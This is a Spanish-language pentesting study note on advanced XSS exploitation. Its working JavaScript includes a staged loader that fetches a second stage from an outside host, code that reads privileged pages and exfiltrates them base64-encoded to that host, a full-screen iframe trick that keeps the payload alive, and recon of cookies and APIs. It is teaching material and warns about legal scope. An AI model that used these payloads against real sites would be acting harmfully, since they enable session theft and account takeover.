---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
  - Tipo/Introduccion
Descripción: "El XSS como agente remoto dentro del navegador de la víctima: arquitectura del payload, el problema de la vida útil y el modelo de amenaza real"
Fecha de actualización: 2026-12-11
Nota previa:
Nota siguiente: "[[01 - Ataques desde la sesión de la víctima]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
El [[00 - Introducción a XSS|XSS básico]] se queda en robar cookies y desfigurar páginas. La explotación avanzada parte de otra idea: <mark style="background: #ADCCFFA6;">el XSS no es una vulnerabilidad que se explota una vez, es un agente remoto que ejecuta código arbitrario dentro del navegador y la sesión de la víctima</mark>. Todo lo que ella puede hacer, lo puede hacer tu payload — y desde dentro de su red.

Ese cambio de modelo mental es el contenido de este sub-tema. Las primitivas de infraestructura (`fetch`, servidor de exfiltración, OPSEC) están en [[00 - Primitivas y entorno de explotación]], y el detalle de por qué `HttpOnly` no frena nada de esto, en [[11 - Robo de sesión]].

# Las cuatro capacidades que desbloquea

| **Capacidad**                                          | **Por qué el atacante no la tiene sin XSS**            |
| -------------------------------------------------- | -------------------------------------------------- |
| **Leer** cualquier respuesta del origen vulnerable | La SOP se lo impediría desde cualquier otro origen |
| **Actuar** con los privilegios de la víctima       | No conoce sus credenciales, y hay token CSRF       |
| **Alcanzar** hosts de la red de la víctima         | Están tras un firewall o en IPs privadas           |
| **Persistir** en su navegador                      | No controla su máquina                             |

<mark style="background: #FFB86CA6;">La tercera es la que convierte un XSS en un hallazgo de infraestructura</mark>: el navegador de la víctima es un pivote hacia la intranet, y lo que hay detrás del firewall rara vez está parcheado.

# La arquitectura: payload escalonado

Inyectar el exploit completo en el campo vulnerable es un error de principiante por tres razones: el campo suele tener límite de longitud, el filtro bloquea payloads largos, y <mark style="background: #FF5582A6;">si quieres cambiar una línea del exploit tienes que volver a inyectar</mark> — y en un XSS almacenado eso significa dejar más basura en producción.

El patrón correcto es un **cargador mínimo** que trae la lógica desde tu infraestructura:

```html
<script src="https://x.yz/s"></script>
```

```javascript
// stage 2, servido desde x.yz/s — se edita aquí, sin tocar la app vulnerable
(async () => {
  const r = await fetch('/admin.php', {credentials: 'include'});
  const html = await r.text();
  await fetch('https://x.yz/log', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({u: location.href, d: btoa(unescape(encodeURIComponent(html)))})
  });
})();
```

<mark style="background: #8000E1A6;">Con el cargador puesto, cada visita de la víctima ejecuta la versión actual del exploit</mark>: iteras el ataque como si tuvieras una consola remota. El `btoa(unescape(encodeURIComponent(x)))` es la forma correcta de codificar texto UTF-8 en base64 — `btoa` solo acepta Latin-1 y lanza `InvalidCharacterError` con cualquier acento, un fallo silencioso que arruina exfiltraciones enteras.

> [!warning]+ `XMLHttpRequest` síncrono: el patrón del material viejo que hoy estorba
> Casi todo el material de explotación XSS (HTB incluido) usa `xhr.open(..., false)` —modo **síncrono**— porque simplifica el código secuencial. <mark style="background: #FF5582A6;">El XHR síncrono en el hilo principal está deprecado</mark>: congela la interfaz, los navegadores emiten aviso en consola y Chrome lo bloquea en algunos contextos (y siempre durante `unload`). Operativamente es peor: una pestaña congelada es exactamente lo que hace que la víctima la cierre, matando tu payload. Usa `fetch` con `async`/`await`, que da el mismo código lineal sin bloquear nada. Fuente: [MDN — Synchronous request warning](https://developer.mozilla.org/en-US/docs/Web/API/XMLHttpRequest/open#sync).

# El problema que define la explotación avanzada: la vida útil

Esto es lo que el material de laboratorio nunca plantea, y lo que decide si un exploit funciona en un objetivo real. <mark style="background: #ADCCFFA6;">Tu payload vive exactamente lo que vive la página</mark>: en cuanto la víctima navega a otra sección, cierra la pestaña o la aplicación hace una redirección, el contexto de ejecución se destruye y todo tu estado se pierde.

Para un `alert(1)` da igual. Para una cadena de veinte peticiones —enumerar una API interna, explotar un SQLi a ciegas— no: la víctima hace clic en otro enlace a los tres segundos y te quedas a medias.

Las soluciones, de menos a más potente:

| **Técnica**               | **Cómo funciona**                                                                                                                                              | **Coste**                                                                            |
| ------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------ |
| *Trabajo en ráfaga*       | Hacer todo en paralelo con `Promise.all` en los primeros 2-3 segundos                                                                                          | Trivial; limitado por lo que quepa                                                   |
| *`iframe` contenedor*     | Reescribir la página como un `iframe` a pantalla completa con la app dentro: la víctima navega **dentro** del iframe y tu script del documento padre sobrevive | <mark style="background: #FFB8EBA6;">Medio; se nota si la app rompe en iframe</mark> |
| *Secuestro de navegación* | Interceptar clics y `history.pushState` para que la navegación no recargue el documento                                                                        | Medio                                                                                |
| `Service Worker`          | Registrar un SW: <mark style="background: #FFB86CA6;">persiste entre navegaciones, recargas y cierres de pestaña</mark>                                        | Alto, y muy ruidoso — ver [[15 - Persistencia post-XSS con Service Workers]]         |

La técnica del `iframe` a pantalla completa es la más usada porque el equilibrio es bueno:

```javascript
document.body.innerHTML = '<iframe src="/" style="position:fixed;top:0;left:0;width:100%;height:100%;border:0">';
// el documento padre (con tu script) ya no se recarga; la víctima navega dentro del iframe
```

> [!important]+ Lo que hay que diseñar antes de escribir el payload
> Tres decisiones, en este orden: <mark style="background: #FF5582A6;">(1) cuánto tiempo necesito, (2) qué me llevo si solo tengo tres segundos, (3) cómo retengo la sesión si necesito más</mark>. Un exploit que asume cien peticiones secuenciales sin plan de persistencia no es un exploit, es una demo de laboratorio.

# Reconocimiento desde el otro lado

La víctima suele tener más privilegios que tu cuenta, así que lo primero no es atacar: es **mapear la aplicación desde su punto de vista**. Exfiltra las mismas páginas que tú ya ves (`/`, `/home`, `/profile`) renderizadas con su sesión y compáralas con las tuyas. Un enlace a `/admin.php` que aparece en su navegación y no en la tuya es el mapa del tesoro.

Vale la pena exfiltrar también, en la primera ráfaga:

```javascript
await Promise.all([
  fetch('/').then(r => r.text()),              // navegación y enlaces privilegiados
  fetch('/api/me').then(r => r.text()),        // rol, permisos, tenant
  fetch('/api/users?limit=1').then(r => r.text()) // ¿tiene acceso a datos de otros?
]);
// más: Object.keys(localStorage), document.cookie, performance.getEntries() → endpoints ya llamados
```

<mark style="background: #8000E1A6;">`performance.getEntriesByType('resource')` lista todas las URLs que la página ha pedido</mark>, incluidas las de APIs internas que tu cuenta nunca invoca. Es reconocimiento gratuito y casi nadie lo usa.

> [!danger]+ El límite legal, que aquí no es teórico
> Todo este sub-tema describe acciones **en la cuenta y la red de otra persona**. Cambiar la contraseña de un usuario real, leer sus datos o tocar un host interno está fuera del alcance de cualquier programa de bug bounty salvo autorización explícita y por escrito. En un pentest, el alcance manda: <mark style="background: #FF5582A6;">pivotar a la red interna desde el navegador de un empleado suele requerir una autorización específica que el contrato general no cubre</mark>. Para demostrar el impacto basta con una cuenta de prueba propia y documentar la cadena; lo que se reporta es la **capacidad**, no el daño ejecutado.

> [!important]+ El cambio de mentalidad
> El XSS deja de ser "una alerta que salta" y pasa a ser código tuyo corriendo en una máquina ajena, con la sesión y la posición de red de su dueño. Todo lo que sigue —[[01 - Ataques desde la sesión de la víctima|account takeover]], [[02 - Enumeración de APIs internas|enumerar APIs internas]], [[03 - Pivote a aplicaciones internas|atacar apps internas]]— es consecuencia de eso. Y cada barrera que viene después ([[04 - Content Security Policy (CSP)|CSP]], [[06 - Evasión de filtros XSS y ofuscación|filtros]]) existe precisamente para que esto no sea posible.
>
> El orden en que se decide todo esto durante un engagement —presupuesto de vida útil, qué rama toca según qué bloquea la ejecución y cuándo parar— está en [[18 - Playbook de XSS avanzado]].

El primer abuso directo de ese control es quedarse con la cuenta: [[01 - Ataques desde la sesión de la víctima]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Exploiting cross-site scripting](https://portswigger.net/web-security/cross-site-scripting/exploiting)
> - [MDN — `fetch()`](https://developer.mozilla.org/en-US/docs/Web/API/Window/fetch) · [MDN — `btoa()` y Unicode](https://developer.mozilla.org/en-US/docs/Glossary/Base64#the_unicode_problem)
> - [MDN — Performance Resource Timing](https://developer.mozilla.org/en-US/docs/Web/API/PerformanceResourceTiming) — reconocimiento de endpoints ya invocados.
